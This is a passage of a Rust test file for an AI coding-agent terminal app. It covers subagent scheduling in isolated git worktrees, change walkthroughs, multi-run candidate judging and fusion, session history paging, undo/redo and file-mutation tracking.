        agent::subagent::AgentLimits::default(),
    );
    let (work, first, _) = configured_test_graph(Some(uuid::Uuid::new_v4()));
    let temp = tempfile::tempdir().unwrap();
    let workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    let result =
        perform_agent_graph_tick(manager.clone(), work.clone(), None, workspace, false).await;

    assert!(result.changed);
    assert!(manager.list().await.is_empty());
    assert!(calls.lock().unwrap().is_empty());
    let work = work.lock().unwrap();
    let task = work
        .plan
        .as_ref()
        .unwrap()
        .tasks
        .iter()
        .find(|task| task.id == first)
        .unwrap();
    assert_eq!(
        task.agent_runtime.state,
        crate::agent_graph::AgentTaskState::Failed
    );
    assert_eq!(task.agent_runtime.attempts.len(), 1);
    assert_eq!(task.agent_runtime.attempts[0].agent_id, None);
}

#[tokio::test]
async fn graph_tick_uses_the_exact_owned_worktree_without_attaching_main() {
    let temp = tempfile::tempdir().unwrap();
    let repository = temp.path().join("repository");
    std::fs::create_dir_all(&repository).unwrap();
    for arguments in [
        vec!["init", "-q"],
        vec!["config", "user.name", "ca test"],
        vec!["config", "user.email", "ca-test@example.invalid"],
    ] {
        assert!(std::process::Command::new("git")
            .args(arguments)
            .current_dir(&repository)
            .status()
            .unwrap()
            .success());
    }
    std::fs::write(repository.join("README.md"), "root\n").unwrap();
    assert!(std::process::Command::new("git")
        .args(["add", "README.md"])
        .current_dir(&repository)
        .status()
        .unwrap()
        .success());
    assert!(std::process::Command::new("git")
        .args(["commit", "-qm", "initial"])
        .current_dir(&repository)
        .status()
        .unwrap()
        .success());
    let store = worktree::WorktreeStore::new(temp.path().join("profile-worktrees"), true);
    let record = store.create(&repository, "agent", None).await.unwrap();
    let original_workspace = workspace::WorkspaceContext::discover(&repository).unwrap();
    let original_root = original_workspace.primary().unwrap().path.clone();
    let (work, _, _) = configured_test_graph(Some(record.id));
    let roots = Arc::new(Mutex::new(Vec::new()));
    let manager = agent::subagent::AgentManager::new(
        Arc::new(GraphWorkspaceRunner {
            roots: roots.clone(),
        }),
        agent::subagent::AgentLimits::default(),
    );

    let result = perform_agent_graph_tick(
        manager.clone(),
        work,
        Some(store),
        original_workspace.clone(),
        false,
    )
    .await;
    assert!(result.changed);
    let id = manager.list().await[0].id;
    manager.await_agent(id).await.unwrap();
    assert_eq!(&*roots.lock().unwrap(), &[record.path]);
    assert_eq!(
        original_workspace.primary().unwrap().path,
        original_root,
        "task-local worktree assignment must not attach the main workspace"
    );
}

struct MultiRunTestRunner {
    requests: Arc<Mutex<Vec<(String, std::path::PathBuf, agent::subagent::AgentRoute)>>>,
}

fn multi_run_structured_stream(name: &str, arguments: serde_json::Value) -> Vec<u8> {
    let delta = serde_json::json!({
        "choices": [{
            "delta": {"tool_calls": [{
                "index": 0,
                "id": format!("{name}-call"),
                "function": {"name": name, "arguments": arguments.to_string()}
            }]},
            "finish_reason": null
        }]
    });
    let finish = serde_json::json!({
        "choices": [{"delta": {}, "finish_reason": "tool_calls"}],
        "usage": {"prompt_tokens": 20, "completion_tokens": 5, "total_tokens": 25}
    });
    format!("data: {delta}\n\ndata: {finish}\n\ndata: [DONE]\n\n").into_bytes()
}

fn test_http_json(request: &[u8]) -> serde_json::Value {
    let header_end = request
        .windows(4)
        .position(|bytes| bytes == b"\r\n\r\n")
        .expect("HTTP headers");
    serde_json::from_slice(&request[header_end + 4..]).expect("JSON request body")
}

fn init_walkthrough_repository() -> tempfile::TempDir {
    let root = tempfile::tempdir().unwrap();
    let run = |args: &[&str]| {
        let status = std::process::Command::new("git")
            .args(args)
            .current_dir(root.path())
            .status()
            .unwrap();
        assert!(status.success(), "git failed: {args:?}");
    };
    run(&["init", "-q"]);
    std::fs::write(root.path().join("lib.rs"), "pub fn value() -> u8 { 1 }\n").unwrap();
    run(&["add", "."]);
    run(&[
        "-c",
        "user.name=Test",
        "-c",
        "user.email=test@example.com",
        "commit",
        "-qm",
        "base",
    ]);
    std::fs::write(root.path().join("lib.rs"), "pub fn value() -> u8 { 2 }\n").unwrap();
    root
}

fn open_test_walkthrough(state: &mut AppState) {
    state.change_walkthrough_generation = 1;
    state.change_walkthrough = Some(change_walkthrough::ChangeWalkthroughState {
        target: changes::ReviewTarget::Working,
        provider: "local".into(),
        model: "side-model".into(),
        status: change_walkthrough::ChangeWalkthroughStatus::Capturing,
        source_hash: None,
        included_files: Vec::new(),
        refusal: None,
        result: None,
        error: None,
        freshness_error: None,
        scroll: 0,
        generation: 1,
    });
}

#[tokio::test]
async fn walkthrough_task_is_isolated_and_stale_monitor_detects_exact_source_change() {
    let report = serde_json::json!({
        "summary":"The function now returns the new value.",
        "steps":[{"order":1,"title":"Update value","files":["lib.rs"],"explanation":"The return literal changes from one to two."}],
        "notes":[]
    });
    let (base_url, server) = btw_one_shot_server(
        "200 OK",
        multi_run_structured_stream("submit_change_walkthrough", report),
    )
    .await;
    let (mut state, config) = btw_state_and_config(base_url);
    let root = init_walkthrough_repository();
    state.cwd = root.path().to_string_lossy().into_owned();
    state.messages = vec![Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::User,
        content: "CANONICAL-CHAT-MUST-NOT-LEAK".into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    }];
    open_test_walkthrough(&mut state);
    let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();
    let task = start_change_walkthrough(&mut state, &config, &tx).unwrap();

    let (source_hash, result) = loop {
        match rx.recv().await.unwrap() {
            StreamMsg::ChangeWalkthroughPrepared {
                source_hash,
                included_files,
                generation,
            } => {
                assert_eq!(generation, 1);
                assert_eq!(included_files, ["lib.rs"]);
                assert_eq!(source_hash.len(), 64);
            }
            StreamMsg::ChangeWalkthroughFinished(task_result) => {
                let ChangeWalkthroughTaskOutcome::Complete {
                    source_hash,
                    included_files,
                    result,
                } = task_result.outcome
                else {
                    panic!("expected complete walkthrough")
                };
                assert_eq!(included_files, ["lib.rs"]);
                break (source_hash, result);
            }
            _ => panic!("unexpected walkthrough event"),
        }
    };
    task.await.unwrap();
    assert_eq!(result.steps[0].files, ["lib.rs"]);

    let request = server.await.unwrap();
    let payload = test_http_json(&request);
    assert_eq!(payload["messages"].as_array().unwrap().len(), 2);
    assert_eq!(payload["tools"].as_array().unwrap().len(), 1);
    assert_eq!(
        payload["tools"][0]["function"]["name"],
        "submit_change_walkthrough"
    );
    let serialized = payload.to_string();
    assert!(serialized.contains(&source_hash));
    assert!(serialized.contains("lib.rs"));
    assert!(!serialized.contains("CANONICAL-CHAT-MUST-NOT-LEAK"));
    assert!(!String::from_utf8_lossy(&request).contains("Authorization:"));

    std::fs::write(root.path().join("lib.rs"), "pub fn value() -> u8 { 3 }\n").unwrap();
    let monitor = start_change_walkthrough_stale_monitor(
        root.path().to_string_lossy().into_owned(),
        changes::ReviewTarget::Working,
        source_hash,
        1,
        &tx,
    );
    match tokio::time::timeout(std::time::Duration::from_secs(3), rx.recv())
        .await
        .unwrap()
        .unwrap()
    {
        StreamMsg::ChangeWalkthroughStale {
            result: Ok(true),
            generation: 1,
        } => {}
        _ => panic!("expected exact-source stale event"),
    }
    monitor.await.unwrap();
}

#[tokio::test]
async fn incomplete_walkthrough_finishes_without_provider_traffic() {
    let (mut state, mut config) = btw_state_and_config("http://127.0.0.1:9/v1".into());
    let root = init_walkthrough_repository();
    std::fs::write(root.path().join("untracked.txt"), "not sent\n").unwrap();
    state.cwd = root.path().to_string_lossy().into_owned();
    config.providers.get_mut("local").unwrap().base_url = "http://127.0.0.1:9/v1".into();
    open_test_walkthrough(&mut state);
    let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();
    let task = start_change_walkthrough(&mut state, &config, &tx).unwrap();
    match rx.recv().await.unwrap() {
        StreamMsg::ChangeWalkthroughFinished(task_result) => {
            let ChangeWalkthroughTaskOutcome::Refused(refusal) = task_result.outcome else {
                panic!("expected local refusal")
            };
            assert_eq!(refusal.untracked_files, ["untracked.txt"]);
        }
        _ => panic!("incomplete input must not enter generating state"),
    }
    task.await.unwrap();
}

#[async_trait::async_trait]
impl agent::subagent::AgentRunner for MultiRunTestRunner {
    async fn run(&self, context: agent::subagent::AgentRunContext) -> Result<String, String> {
        let root = context
            .request
            .workspace
            .primary()
            .expect("candidate root")
            .path
            .clone();
        let route = context.request.route.expect("candidate route");
        self.requests
            .lock()
            .unwrap()
            .push((context.request.task.clone(), root.clone(), route));
        Ok(format!("completed in {}", root.display()))
    }
}

#[tokio::test]
async fn multi_run_start_uses_same_request_and_distinct_owned_worktrees_without_attaching() {
    let temp = tempfile::tempdir().unwrap();
    let repository = temp.path().join("repository");
    std::fs::create_dir_all(&repository).unwrap();
    for arguments in [
        vec!["init", "-q"],
        vec!["config", "user.name", "ca test"],
        vec!["config", "user.email", "ca-test@example.invalid"],
    ] {
        assert!(std::process::Command::new("git")
            .args(arguments)
            .current_dir(&repository)
            .status()
            .unwrap()
            .success());
    }
    std::fs::write(repository.join("README.md"), "unchanged main\n").unwrap();
    assert!(std::process::Command::new("git")
        .args(["add", "README.md"])
        .current_dir(&repository)
        .status()
        .unwrap()
        .success());
    assert!(std::process::Command::new("git")
        .args(["commit", "-qm", "initial"])
        .current_dir(&repository)
        .status()
        .unwrap()
        .success());

    let current = ModelInfo {
        provider: "alpha".into(),
        id: "one".into(),
        display_name: "one".into(),
    };
    let other = ModelInfo {
        provider: "beta".into(),
        id: "two".into(),
        display_name: "two".into(),
    };
    let definition = crate::multi_run::MultiRunDefinition::build(
        "implement the exact same task",
        2,
        Some(&current),
        &[current.clone(), other],
    )
    .unwrap();
    let run = crate::multi_run::MultiRunState::preview(definition, "frozen context".into());
    let store = worktree::WorktreeStore::new(temp.path().join("profile-worktrees"), true);
    let requests = Arc::new(Mutex::new(Vec::new()));
    let manager = agent::subagent::AgentManager::new(
        Arc::new(MultiRunTestRunner {
            requests: requests.clone(),
        }),
        agent::subagent::AgentLimits {
            max_concurrent: 2,
            max_children_per_turn: 5,
            ..agent::subagent::AgentLimits::default()
        },
    );

    let started = perform_multi_run_start(
        run,
        store.clone(),
        repository.clone(),
        manager.clone(),
        false,
    )
    .await
    .unwrap();
    assert_eq!(started.status, crate::multi_run::MultiRunStatus::Running);
    for candidate in &started.candidates {
        manager
            .await_agent(candidate.agent_id.unwrap())
            .await
            .unwrap();
    }
    let refreshed = perform_multi_run_refresh(
        started,
        manager,
        store.clone(),
        std::collections::HashMap::new(),
    )
    .await
    .unwrap();
    assert_eq!(
        refreshed.status,
        crate::multi_run::MultiRunStatus::ReadyToJudge
    );
    assert!(refreshed
        .candidates
        .iter()
        .all(|candidate| candidate.evidence.is_some()));
    {
        let requests = requests.lock().unwrap();
        assert_eq!(requests.len(), 2);
        assert!(requests
            .iter()
            .all(|(task, _, _)| task == "implement the exact same task"));
        assert_ne!(requests[0].1, requests[1].1);
        assert_ne!(requests[0].2, requests[1].2);
        assert!(requests
            .iter()
            .all(|(_, root, _)| root != &repository.canonicalize().unwrap()));
    }
    assert_eq!(store.records().unwrap().len(), 2);
    assert_eq!(
        std::fs::read_to_string(repository.join("README.md")).unwrap(),
        "unchanged main\n"
    );
    let (base_url, provider_requests) = test_provider_sequence(vec![
        (
            "200 OK",
            multi_run_structured_stream(
                "report_multi_run_judgment",
                serde_json::json!({
                    "winner": 2,
                    "rationale": "Candidate 2 is the better evidence-backed result"
                }),
            ),
        ),
        (
            "200 OK",
            multi_run_structured_stream(
                "report_multi_run_fusion",
                serde_json::json!({
                    "source": 2,
                    "plan": "Inspect candidate 2 and integrate it explicitly"
                }),
            ),
        ),
    ])
    .await;
    let request_store = crate::request::RequestStore::default();
    let client = agent::AgentClient::with_request_store(
        "judge-provider",
        &config::ProviderConfig {
            google: None,
            tool_schema_policy: Default::default(),
            base_url,
            api_key: String::new(),
            protocol: agent::ProviderProtocol::ChatCompletions,
            prompt_cache_mode: crate::config::PromptCacheMode::Implicit,
            models: vec!["judge-model".into()],
            timeout: config::ProviderTimeoutConfig::default(),
        },
        "judge-model",
        request_store.clone(),
    );
    let ledger = Arc::new(Mutex::new(usage::UsageLedger::default()));
    let judged = perform_multi_run_judge(
        refreshed,
        store.clone(),
        client.clone(),
        usage::UsageRecorder::new(
            ledger.clone(),
            usage::UsageKind::MultiRunJudge,
            "judge-provider",
            "judge-model",
        ),
    )
    .await
    .unwrap();
    assert_eq!(judged.status, crate::multi_run::MultiRunStatus::Judged);
    assert_eq!(
        judged.judgment.as_ref().unwrap().winner,
        crate::multi_run::CandidateId(2)
    );
    let fused = perform_multi_run_fusion(
        judged,
        store,
        client,
        usage::UsageRecorder::new(
            ledger.clone(),
            usage::UsageKind::MultiRunFusion,
            "judge-provider",
            "judge-model",
        ),
    )
    .await
    .unwrap();
    assert_eq!(fused.status, crate::multi_run::MultiRunStatus::Complete);
    assert_eq!(
        fused.fusion.as_ref().unwrap().source,
        crate::multi_run::CandidateId(2)
    );

    let provider_requests = provider_requests.await.unwrap();
    assert_eq!(provider_requests.len(), 2);
    for (request, expected) in provider_requests
        .iter()
        .zip(["report_multi_run_judgment", "report_multi_run_fusion"])
    {
        let body = test_http_json(request);
        let tools = body["tools"].as_array().expect("one structured schema");
        assert_eq!(tools.len(), 1);
        assert_eq!(tools[0]["function"]["name"], expected);
        let serialized = body.to_string();
        assert!(!serialized.contains("read_file"));
        assert!(!serialized.contains("run_command"));
        assert!(!serialized.contains("apply_patch"));
    }
    let usage = ledger.lock().unwrap().snapshot();
    assert_eq!(usage.records.len(), 2);
    assert_eq!(usage.records[0].kind, usage::UsageKind::MultiRunJudge);
    assert_eq!(usage.records[1].kind, usage::UsageKind::MultiRunFusion);
    assert!(usage
        .records
        .iter()
        .all(|record| record.outcome == usage::UsageOutcome::Completed));
    assert_eq!(
        request_store.snapshot().unwrap().kind,
        crate::request::RequestKind::MultiRunFusion
    );
}

#[test]
fn paged_session_history_prepends_in_order_and_blocks_partial_save() {
    let temp = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(temp.path());
    let mut state = AppState::new(context::ShellHistory::in_memory());
    let recent = vec![
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::User,
            content: "recent user".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::DateTime::from_timestamp(3, 0).unwrap(),
            response_items: Vec::new(),
        },
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::Assistant,
            content: "recent answer".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::DateTime::from_timestamp(4, 0).unwrap(),
            response_items: Vec::new(),
        },
    ];
    let session = session::SessionV2::new("Paged", "/workspace", "local", "coder", recent.clone());
    let id = session.id;
    state.messages = recent;
    state.current_session = Some(session);
    state.session_history = Some(crate::app::SessionHistoryState {
        storage_key: id.to_string(),
        session_id: id,
        storage_generation: uuid::Uuid::nil(),
        start_index: 2,
        total_messages: 4,
        busy: true,
        request_older: false,
        request_full: false,
        resume_submit: false,
        generation: 7,
        error: None,
    });
    state.transcript_scroll.observe_rendered_maximum(40);
    state.transcript_scroll.page_up(11);
    let error = save_current_session(&mut state, &store).unwrap_err();
    assert_eq!(error.kind(), std::io::ErrorKind::WouldBlock);
    assert!(!temp.path().join(format!("{id}.json")).exists());

    let older = vec![
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::User,
            content: "old user".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::DateTime::from_timestamp(1, 0).unwrap(),
            response_items: Vec::new(),
        },
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::Assistant,
            content: "old answer".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::DateTime::from_timestamp(2, 0).unwrap(),
            response_items: Vec::new(),
        },
    ];
    apply_session_history_result(
        &mut state,
        SessionHistoryTaskResult {
            generation: 7,
            outcome: Ok(SessionHistoryTaskOutcome::Page(
                session::SessionHistoryPage {
                    storage_key: id.to_string(),
                    session_id: id,
                    storage_generation: uuid::Uuid::nil(),
                    start_index: 0,
                    total_messages: 4,
                    messages: older,
                },
            )),
        },
    );
    assert_eq!(
        state
            .messages
            .iter()
            .map(|message| message.content.as_str())
            .collect::<Vec<_>>(),
        ["old user", "old answer", "recent user", "recent answer"]
    );
    assert_eq!(state.session_history.as_ref().unwrap().start_index, 0);
    assert_eq!(
        state.transcript_scroll.bottom_offset(),
        11,
        "prepend must retain bottom anchor"
    );
    save_current_session(&mut state, &store).unwrap();
    assert_eq!(store.load(&id.to_string()).unwrap().messages.len(), 4);
}

#[tokio::test]
async fn resumed_bundle_hydrates_complete_history_on_the_blocking_worker() {
    let temp = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(temp.path().join("sessions"));
    let mut saved = session::SessionV2::new(
        "Long",
        temp.path().to_string_lossy(),
        "local",
        "coder",
        (0..130)
            .map(|index| Message {
                retrieved_spans: Some(Vec::new()),
                role: if index % 2 == 0 {
                    Role::User
                } else {
                    Role::Assistant
                },
                content: format!("message-{index:03}"),
                tool_calls: None,
                thinking: None,
                timestamp: chrono::DateTime::from_timestamp(index + 1, 0).unwrap(),
                response_items: Vec::new(),
            })
            .collect(),
    );
    store.save(&mut saved).unwrap();
    let mut state = AppState::new(context::ShellHistory::in_memory());
    let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();
    let mut load_handle = None;
    let mut history_handle = None;
    start_session_load(
        &mut state,
        &store,
        saved.id.to_string(),
        &tx,
        &mut load_handle,
        &mut history_handle,
    );
    assert!(state.session_load_busy);
    let StreamMsg::SessionLoaded { result, generation } = rx.recv().await.unwrap() else {
        panic!("expected session load result")
    };
    apply_session_load_result(&mut state, *result, generation);
    load_handle.take().unwrap().await.unwrap();
    assert_eq!(state.messages.len(), 64);
    let history = state.session_history.as_mut().unwrap();
    history.request_full = true;
    history.resume_submit = true;
    start_pending_session_history(&mut state, &store, &tx, &mut history_handle);
    assert!(state.session_history.as_ref().unwrap().busy);

    let StreamMsg::SessionHistory(result) = rx.recv().await.unwrap() else {
        panic!("expected history result")
    };
    apply_session_history_result(&mut state, result);
    history_handle.take().unwrap().await.unwrap();
    assert_eq!(state.messages.len(), 130);
    assert_eq!(state.messages[0].content, "message-000");
    assert!(state.session_history.as_ref().unwrap().is_complete());
    assert!(state.session_history.as_ref().unwrap().resume_submit);
    assert_eq!(state.current_session.as_ref().unwrap().messages.len(), 130);
}

#[test]
fn multi_run_command_rejects_bare_and_invalid_counts_before_activity() {
    let config = CaConfig::default_config();
    let mut bare = AppState::new(context::ShellHistory::in_memory());
    bare.active_profile = runtime::ActiveProfile::Bare;
    bare.run_capabilities = runtime::RunCapabilities::for_profile(&runtime::ActiveProfile::Bare);
    open_multi_run_manager(&mut bare, &config, "2 never start");
    assert!(bare.multi_run_manager.is_none());
    assert!(bare
        .status_message
        .as_deref()
        .is_some_and(|message| message.contains("persistent profile-owned worktrees")));

    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.current_model = Some(ModelInfo {
        provider: "mimo".into(),
        id: "mimo-v2.5-pro".into(),
        display_name: "mimo-v2.5-pro".into(),
    });
    state.model_list = vec![state.current_model.clone().unwrap()];
    open_multi_run_manager(&mut state, &config, "6 never start");
    let manager = state.multi_run_manager.unwrap();
    assert!(manager.editing);
    assert!(manager.run.is_none());
    assert!(manager
        .error
        .as_deref()
        .is_some_and(|error| error.contains("2-5 candidates")));
    assert!(state.multi_run_stashed.is_none());
}

#[test]
fn undo_and_redo_commands_use_generation_safe_process_history_only() {
    crate::parallel_parts::clear_process_merge_for_test();
    let root = tempfile::tempdir().unwrap();
    let path = root.path().join("tracked.txt");
    std::fs::write(&path, "after").unwrap();
    let config_path = root.path().join("config.toml");
    let config_store = ConfigStore::new(&config_path);
    let config = CaConfig::default_config();
    let session_store = session::SessionStore::new(root.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::User,
        content: "canonical stays".into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    state
        .undo_stack
        .record(crate::undo::FileMutationReceipt::new(
            path.clone(),
            "write_file",
            crate::undo::FileState::Utf8("before".into()),
            crate::undo::FileState::Utf8("after".into()),
        ));

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Undo,
            args: String::new(),
        },
        &session_store,
        &config,
        &config_store,
    );
    assert_eq!(state.undo_request, Some(crate::undo::UndoDirection::Undo));
    let operation = state
        .undo_stack
        .prepare(crate::undo::UndoDirection::Undo)
        .unwrap();
    crate::undo::perform(&operation).unwrap();
    state.undo_generation = 7;
    state.undo_busy = true;
    assert!(apply_undo_task_result(
        &mut state,
        UndoTaskResult {
            generation: 7,
            operation,
            result: Ok(()),
            diagnostics: Some(
                "LSP diagnostics [rust]: 1\n- warning [rustc] 1:1-1:2 — restored".into(),
            ),
            durable: None,
        },
    ));
    assert_eq!(std::fs::read_to_string(&path).unwrap(), "before");
    assert!(!state.undo_busy);
    assert_eq!(state.messages.len(), 1);
    assert_eq!(state.messages[0].content, "canonical stays");
    assert!(state.current_session.is_none());
    assert!(state.pager_open);
    assert!(state.pager_content.contains("restored"));

    state.undo_request = None;
    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Redo,
            args: String::new(),
        },
        &session_store,
        &config,
        &config_store,
    );
    assert_eq!(state.undo_request, Some(crate::undo::UndoDirection::Redo));
}

#[test]
fn post_edit_diagnostics_append_without_replacing_success_or_undo_receipt() {
    let receipt = crate::undo::FileMutationReceipt::new(
        std::path::PathBuf::from("/workspace/sample.rs"),
        "edit_file",
        crate::undo::FileState::Utf8("before".into()),
        crate::undo::FileState::Utf8("after".into()),
    );
    let mut result = crate::agent::registry::ToolExecutionResult::SuccessMutation {
        marker: "@@ sample.rs @@".into(),
        mutation: receipt.clone().into(),
    };
    append_mutation_diagnostics(
        &mut result,
        "LSP diagnostics [rust]: 1\n- error [rustc/E0001] 1:1-1:2 — safe",
    );
    assert!(result.is_success());
    assert_eq!(result.mutation(), Some(&receipt));
    assert!(result.model_text().contains("@@ sample.rs @@"));
    assert!(result.model_text().contains("rustc/E0001"));
    assert!(result.model_text().contains("sample.rs:1:"));
    let empty = crate::agent::registry::ToolExecutionResult::SuccessMutation {
        marker: "@@ sample.rs @@".into(),
        mutation: receipt.into(),
    };
    let mut untouched = empty;
    append_mutation_diagnostics(&mut untouched, "");
    assert_eq!(untouched.model_text(), "@@ sample.rs @@");
}

#[test]
fn preserve_interrupted_assistant_retries_repeated_prose_once() {
    fn streaming(content: &str, thinking: Option<String>, called_tool: bool) -> StreamingState {
        StreamingState {
            provider_text: Default::default(),
            content: content.to_string(),
            tool_calls: if called_tool {
                vec![PartialToolCall {
                    index: 0,
                    id: Some("call-1".into()),
                    name: Some("read_file".into()),
                    arguments: "{}".into(),
                }]
            } else {
                Vec::new()
            },
            thinking,
            response_items: Vec::new(),
            last_usage: None,
            usage_handle: usage::UsageHandle::test_handle(),
            reasoning_started_at: None,
            reasoning_duration: None,
            generation_started_at: None,
        }
    }
    fn assistant(content: &str) -> Message {
        Message {
            retrieved_spans: None,
            role: Role::Assistant,
            content: content.to_string(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        }
    }

    let repeated = "t".repeat(crate::prose_recovery::MAX_TEXT_BYTES + 512);
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.messages.push(assistant(&repeated));
    state.streaming = Some(streaming(
        &repeated,
        Some("r".repeat(crate::prose_recovery::MAX_REASONING_BYTES + 512)),
        false,
    ));
    preserve_interrupted_assistant(&mut state);
    let retried = state.messages.last().expect("retried message");
    assert!(retried
        .content
        .contains(crate::prose_recovery::REPEAT_REMINDER));
    assert!(retried.content.len() < repeated.len() + 200);
    assert_eq!(
        retried.thinking.as_ref().map(String::len),
        Some(crate::prose_recovery::MAX_REASONING_BYTES)
    );
    assert_eq!(retried.content.matches("repeated itself").count(), 1);

    let stored = retried.content.clone();
    state.streaming = Some(streaming(&stored, Some("because".into()), false));
    preserve_interrupted_assistant(&mut state);
    let second = state.messages.last().expect("second message");
    assert_eq!(second.content, stored);
    assert_eq!(second.content.matches("repeated itself").count(), 1);

    let mut tool_state = AppState::new(context::ShellHistory::in_memory());
    tool_state.messages.push(assistant("same prose"));
    tool_state.streaming = Some(streaming("same prose", Some("because".into()), true));
    preserve_interrupted_assistant(&mut tool_state);
    let kept = tool_state.messages.last().expect("tool turn");
    assert_eq!(kept.content, "same prose");
    assert!(!kept.content.contains("repeated itself"));
}

#[test]
fn a_server_flagged_loop_is_retried_once_and_a_tool_turn_is_kept() {
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.streaming = Some(StreamingState {
        provider_text: Default::default(),
        content: "looping reply".into(),
        tool_calls: Vec::new(),
        thinking: Some("because".into()),
        response_items: Vec::new(),
        last_usage: None,
        usage_handle: usage::UsageHandle::test_handle(),
        reasoning_started_at: None,
        reasoning_duration: None,
        generation_started_at: None,
    });
    assert!(prepare_server_loop_resample(&mut state));
    assert!(state.streaming.is_none());
    assert_eq!(state.server_loop_resamples, 1);
    assert!(prepare_server_loop_resample(&mut state));
    assert_eq!(state.server_loop_resamples, 2);
    let stored = state.messages.first().expect("stored reply");
    assert!(stored
        .content
        .contains(crate::prose_recovery::REPEAT_REMINDER));
    assert!(stored.content.contains("looping reply"));
    assert_eq!(stored.thinking.as_deref(), Some("because"));
    assert!(!prepare_server_loop_resample(&mut state));

    let mut tool_state = AppState::new(context::ShellHistory::in_memory());
    tool_state.streaming = Some(StreamingState {
        provider_text: Default::default(),
        content: "same prose".into(),
        tool_calls: vec![PartialToolCall {
            index: 0,
            id: Some("call-1".into()),
            name: Some("read_file".into()),
            arguments: "{}".into(),
        }],
        thinking: None,
        response_items: Vec::new(),
        last_usage: None,
        usage_handle: usage::UsageHandle::test_handle(),
        reasoning_started_at: None,
        reasoning_duration: None,
        generation_started_at: None,
    });
    assert!(prepare_server_loop_resample(&mut tool_state));
    assert!(tool_state.streaming.is_none());
    assert_eq!(tool_state.messages.len(), 1);
    assert!(tool_state.messages[0].tool_calls.is_none());
    assert_eq!(tool_state.server_loop_resamples, 1);
}

#[test]
fn retaining_a_mutation_records_exact_process_only_activity_metadata() {
    let root = tempfile::tempdir().unwrap();
    let root_path = root.path().canonicalize().unwrap();
    let receipt = crate::undo::FileMutationReceipt::new(
        root_path.join("new.rs"),
        "write_file",
        crate::undo::FileState::Missing,
        crate::undo::FileState::Utf8("new".into()),
    );
    let result = crate::agent::registry::ToolExecutionResult::SuccessMutation {
        marker: "@@ new.rs (Created, 3 bytes) @@\n+new".into(),
        mutation: receipt.into(),
    };
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.workspace =
        workspace::WorkspaceContext::from_primary(root_path.clone(), root_path.clone());

    retain_file_mutation(&mut state, "write-call", &result);

    assert_eq!(
        state.file_activity_presentations.get("write-call"),
        Some(&crate::app::FileActivityPresentation {
            path: root_path.join("new.rs"),
            kind: crate::app::FileActivityKind::Created,
        })
    );
    assert_eq!(
        state.mechanistic_changed_paths,
        std::collections::BTreeSet::from(["new.rs".to_string()])
    );
    assert!(state
        .undo_stack
        .prepare(crate::undo::UndoDirection::Undo)
        .is_some());
    assert_eq!(state.artifact_ledger.entries().len(), 1);
    assert_eq!(state.artifact_ledger.entries()[0].relative_path, "new.rs");

    let edited =
        crate::app::FileActivityPresentation::from_receipt(&crate::undo::FileMutationReceipt::new(
            "/workspace/edited.rs".into(),
            "edit_file",
            crate::undo::FileState::Utf8("before".into()),
            crate::undo::FileState::Utf8("after".into()),
        ));
    let deleted =
        crate::app::FileActivityPresentation::from_receipt(&crate::undo::FileMutationReceipt::new(
            "/workspace/deleted.rs".into(),
            "delete_file",
            crate::undo::FileState::Utf8("before".into()),
            crate::undo::FileState::Missing,
        ));
    assert_eq!(edited.kind, crate::app::FileActivityKind::Edited);
    assert_eq!(deleted.kind, crate::app::FileActivityKind::Deleted);
}

#[test]
fn hashline_mutations_flow_through_undo_activity_and_artifact_ledgers() {
    let root = tempfile::tempdir().unwrap();
    let root_path = root.path().canonicalize().unwrap();
    let path = root_path.join("anchored.rs");
    let receipt = crate::undo::FileMutationReceipt::new(
        path.clone(),
        "hashline_edit",
        crate::undo::FileState::Utf8("before\n".into()),
        crate::undo::FileState::Utf8("after\n".into()),
    );
    let result = crate::agent::registry::ToolExecutionResult::SuccessMutation {
        marker: "@@ anchored.rs (anchored lines 1-1) @@".into(),
        mutation: receipt.into(),
    };
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.workspace =
        workspace::WorkspaceContext::from_primary(root_path.clone(), root_path.clone());

    retain_file_mutation(&mut state, "hashline-call", &result);

    assert_eq!(
        state.file_activity_presentations.get("hashline-call"),
        Some(&crate::app::FileActivityPresentation {
            path,
            kind: crate::app::FileActivityKind::Edited,
        })
    );
    assert!(state
        .undo_stack
        .prepare(crate::undo::UndoDirection::Undo)
        .is_some());
    assert_eq!(state.artifact_ledger.entries().len(), 1);
    assert_eq!(
        state.artifact_ledger.entries()[0].relative_path,
        "anchored.rs"
    );
}

#[test]
fn successful_read_tracking_is_explicit_and_records_no_content() {
    let root = tempfile::tempdir().unwrap();
    let root_path = root.path().canonicalize().unwrap();
    std::fs::write(root_path.join("read.txt"), "artifact-content-sentinel").unwrap();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.workspace =
        workspace::WorkspaceContext::from_primary(root_path.clone(), root_path.clone());
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::Assistant,
        content: String::new(),
        tool_calls: Some(vec![ToolCall {
            observation: None,
            output_source: None,
            arguments_retrieved_spans: Vec::new(),
